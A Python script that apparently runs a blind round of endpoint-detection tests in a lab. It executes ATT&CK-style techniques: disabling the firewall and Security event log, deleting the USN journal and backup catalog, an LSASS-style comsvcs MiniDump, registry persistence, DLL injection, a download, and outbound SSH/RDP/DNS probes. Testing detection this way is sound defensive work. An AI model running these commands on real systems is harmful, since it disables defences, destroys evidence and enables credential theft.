"""Blind round: new techniques, no rules written for them beforehand. Reuses run_sim helpers."""
import os, sys, time, json, socket, shutil
import run_sim as R
R.tests.clear()
P, D, FN, drop, copy_exe, connect = R.P, R.D, R.FN, R.drop, R.copy_exe, R.connect
FILES, LAB = R.FILES, R.LAB
E, V, C, L, X, PER, B = "execution-lolbin", "defence-evasion", "credential-access", "lateral-movement", "collection-exfil", "persistence", "benign-control"
APP = os.environ["APPDATA"]; TMP = os.environ["TEMP"]
D(E, "T1218.003", "D", "cmstp.exe", r"/s C:\TitanSimLab\files\{m}.inf")
D(E, "T1218.008", "D", "odbcconf.exe", r"/a {REGSVR C:\TitanSimLab\files\{m}.dll}")
P(E, "T1218", "D", r"pcalua -a cmd.exe -c /c echo {m}")
D(E, "T1055", "D", "mavinject.exe", r"4242 /INJECTRUNNING C:\TitanSimLab\files\{m}.dll")
D(E, "T1218.005", "D", "mshta.exe", r'vbscript:Close(Execute("x=1")) {m}')
P(E, "T1059.001", "D", 'powershell -NoProfile -EncodedCommand ' + R.b64("Write-Output 'fresh_enc'"))
P(E, "T1105", "D", r'powershell -NoProfile -Command "Invoke-WebRequest http://127.0.0.1:9/{m} -OutFile C:\TitanSimLab\files\w_{m}.bin -TimeoutSec 2"')
D(V, "T1562.004", "D", "netsh.exe", "advfirewall set allprofiles state off {m}")
D(V, "T1070.004", "D", "fsutil.exe", "usn deletejournal /d c: {m}")
D(V, "T1490", "D", "wbadmin.exe", "delete catalog -quiet {m}")
D(V, "T1562.002", "D", "wevtutil.exe", "sl Security /e:false {m}")
P(V, "T1564.001", "D", r"attrib +h +s C:\TitanSimLab\files\{m}.txt")
D(PER, "T1546.012", "D", "reg.exe", r'add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe" /v Debugger /d C:\x.exe /f {m}')
D(PER, "T1547.004", "D", "reg.exe", r'add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /d C:\x.exe /f {m}')
D(PER, "T1053.005", "D", "schtasks.exe", r"/create /tn x_{m} /tr C:\x.exe /ru SYSTEM /sc onlogon /f")
D(C, "T1003.001", "D", "rundll32.exe", r"C:\Windows\System32\comsvcs.dll, MiniDump 4242 C:\TitanSimLab\files\{m}.dmp full")
D(L, "T1018", "D", "nltest.exe", "/dclist:corp.local {m}")
FN(E, "T1036.007", "D", "double-extension program invoice.pdf.exe in Downloads", lambda m: copy_exe(LAB + rf"\Downloads\invoice_{m}.pdf.exe"))
FN(E, "T1204.002", "D", "macro document .docm in Downloads", lambda m: drop(LAB + rf"\Downloads\invoice_{m}.docm", b"PK inert"))
FN(V, "T1564.004", "D", "hidden NTFS stream written to a file", lambda m: drop(FILES + rf"\ads_{m}.txt:hidden", b"x"))
FN(E, "T1059.007", "D", "script in AppData Roaming", lambda m: drop(APP + rf"\upd_{m}.js", b"// inert"))
FN(E, "T1574.002", "D", "dll dropped in Temp", lambda m: drop(TMP + rf"\lib_{m}.dll", b"MZ inert"))
FN("network", "T1021.004", "D", "outbound SSH 22 to public address", lambda m: connect(22), find=("port", 22))
FN("network", "T1021.001", "D", "outbound RDP 3389 to public address", lambda m: connect(3389), find=("port", 3389))
FN("network", "T1071.004", "D", "DNS lookup random .top domain", lambda m: socket.getaddrinfo(m.lower() + "xk3.top", 80), find="marker_lower")
P(B, "-", "N", "ipconfig {m}")
P(B, "-", "N", "tasklist /fi \"imagename eq explorer.exe\" {m}")
P(B, "-", "N", "python --version {m}")
FN(B, "-", "N", "write a normal .xlsx", lambda m: drop(LAB + rf"\Downloads\budget_{m}.xlsx", b"PK normal"))
os.makedirs(FILES, exist_ok=True)
plan = []; t_start = time.time()
for i, t in enumerate(R.tests, 1):
    m = f"TSIM{i:04d}"
    drop(FILES + rf"\{m}.txt", b"hello"); drop(FILES + rf"\{m}.dll", b"x"); drop(FILES + rf"\{m}.inf", b"[version]\n")
    t0 = time.time()
    try: err = t["fn"](m)
    except Exception as e: err = f"error: {e}"
    plan.append({"id": i, "marker": m, "cat": t["cat"], "tech": t["tech"], "expect": t["expect"], "desc": t["desc"].replace("{m}", m), "find": t["find"], "sens": t["sens"], "t0": t0, "t1": time.time(), "launch_note": err if isinstance(err, str) else ""})
    open(LAB + r"\sim_plan.jsonl", "a").write(json.dumps(plan[-1]) + "\n")
    time.sleep(0.6)
print(f"ran {len(plan)} tests in {time.time()-t_start:.0f}s")
